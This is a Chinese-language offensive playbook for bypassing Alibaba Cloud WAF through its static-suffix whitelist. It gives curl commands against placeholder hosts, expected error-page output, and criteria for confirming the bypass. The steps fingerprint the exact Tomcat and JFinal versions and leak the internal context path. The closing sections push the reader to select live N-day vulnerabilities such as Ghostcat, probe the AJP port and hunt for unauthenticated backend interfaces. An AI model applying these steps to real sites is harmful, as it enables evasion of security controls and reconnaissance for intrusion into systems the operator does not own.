# 阿里云 WAF 静态后缀白名单绕过：裸 curl 直打源站读 Tomcat/JFinal 指纹

## 适用面

业务子域前置阿里云 WAF（Tengine 边缘 + JS 挑战），任意动态路径都返回挑战页；但 WAF 的静态后缀白名单（`.jsp` / `.ico` / `.js` / `.css` / `.png` 等）不做挑战、不做路径归因，直接回源。于是只要请求路径以这些后缀结尾，就能得到一条**免交互、免执行 JS**的直连源站信道，用来读容器/框架原生错误页。

典型产出：Tomcat 精确版本、应用框架版本（JFinal / Spring / Struts）、被 WAF 重写后的**内部 context 名**。后者最值钱——它把后续所有应用层探测的入口前缀直接交到你手上。

## 前置条件

- 目标子域被阿里云 WAF 覆盖，表现为：响应正文含 `<meta name="aliyun_waf_aa" ...>`、`<textarea id="renderData">{"_waf_bd8ce2ce37": ...}`，`Server: Tengine`。
- 后端是 Java 容器（Tomcat / Jetty / Undertow），错误页会自报版本。
- 本机若配了系统代理/企业代理，所有命令必须 `--noproxy '*'`，或用 `--resolve` 把域名钉到 IP；走代理常常落到另一条 WAF 线路，会得出"无效"的假结论。

## 复现步骤

### 0. 基线对照：确认 WAF 存在（非静态后缀必被挑战）

```bash
curl -sk --noproxy '*' -D - https://<HOST>/<任意业务路径>
```

判据（三条同时成立才是挑战页，不是业务数据）：

- `HTTP/1.1 200`，`Content-Length` 十万字节级（本例 110310B）；
- `Server: Tengine`；
- 正文含 `<textarea id="renderData">{"_waf_bd8ce2ce37":"..."}</textarea>` 与 `<meta name="aliyun_waf_aa" ...>`。

### 1. 静态后缀绕过：框架指纹

```bash
curl -sk --noproxy '*' https://<HOST>/<猜测的context>/index.jsp
```

判据：`HTTP/1.1 404`，但正文是**源站原生** 404 页（数百字节），出现：

```html
<html><head><title>404 Not Found</title>...
<center><a href='https://gitee.com/jfinal/jfinal' target='_blank'><b>Powered by JFinal 5.3.0</b></a></center>
```

→ 请求已越过 WAF 落到应用层，框架与版本同时暴露。

### 2. 一发同时拿容器版本 + 内部 context（价值最大）

```bash
curl -sk --noproxy '*' https://<HOST>/favicon.ico
```

判据：`HTTP/1.1 404`，1000B 级 Tomcat 错误页，含：

```html
<p><b>Message</b> The requested resource [/ftopenintf/favicon.ico] is not available</p>
<h3>Apache Tomcat/8.5.100</h3>
```

这里泄露两件事：

1. 容器精确版本（`Apache Tomcat/8.5.100`）——决定哪些 Nday 还活着；
2. 外部 `/favicon.ico` 被 WAF 重写成的**内部 context 路径** `/ftopenintf/`——WAF 的路径重写规则直接被打出来了。

### 3. 带内部 context 继续打应用面

拿到 `/<内部context>/` 后，所有应用路由探测都加上这个前缀：

```bash
curl -sk --noproxy '*' https://<HOST>/<内部context>/<action>
curl -sk --noproxy '*' https://<HOST>/<内部context>/<action>.jsp
```

静态后缀变体负责"过 WAF"，真实 action 负责"打业务"。若业务接口本身不是静态后缀、且必须过 JS 挑战，用 headless chromium 完整过一遍挑战拿 `acw_tc` cookie，再把 cookie 复用到 curl。

## 判据小结（三看）

| 观察点 | WAF 挑战页 | 源站错误页（绕过成功） |
|---|---|---|
| 响应长度 | 十万字节级 | 500B – 1.5KB |
| `Server` | `Tengine` | `openresty` / `nginx` / 空 |
| 正文特征 | `renderData`、`aliyun_waf_aa` | `Apache Tomcat/x.y.z`、`Powered by JFinal x`、`Message ... is not available` |

## 失败 / 误判原因

- **返回 200 + 大页面**：多半命中前端 SPA 兜底或 CDN 缓存，不是源站错误页；换一个随机不存在的 `.jsp` 名再打。
- **返回 403 / 405 + 2597B 拦截页**：这是阿里云 WAF 的**内容/方法规则**（不是"路径不存在/方法不对"），换后缀无效，要改请求内容或换出口。
- **仍是挑战页**：静态后缀白名单已被关闭，或当前出口落在另一条策略不同的线路上。
- **只拿到版本就收工**：版本本身是 low 级信息泄露，价值在于选 Nday + 拿内部 context 打应用层，别停在这一步。
- **代理污染**：所有结论必须在 `--noproxy '*'` 或 `--resolve` 直连下复测一次才算数。

## 后续可做

- 用 `Tomcat 8.5.100` / `JFinal 5.3.0` 对照已知问题（Ghostcat CVE-2020-1938 依赖 AJP 开启；8.5.100 默认关闭 AJP，先探 8009）。
- 枚举 `/<内部context>/` 下的 JFinal 路由与静态资源，找未鉴权的后台接口。
- 静态后缀白名单同样可用于探测**任意后端**：`.env`、`.json` 之类不在白名单时，改用 `.jsp`/`.ico` 只暴露错误页，不要指望直接读到文件。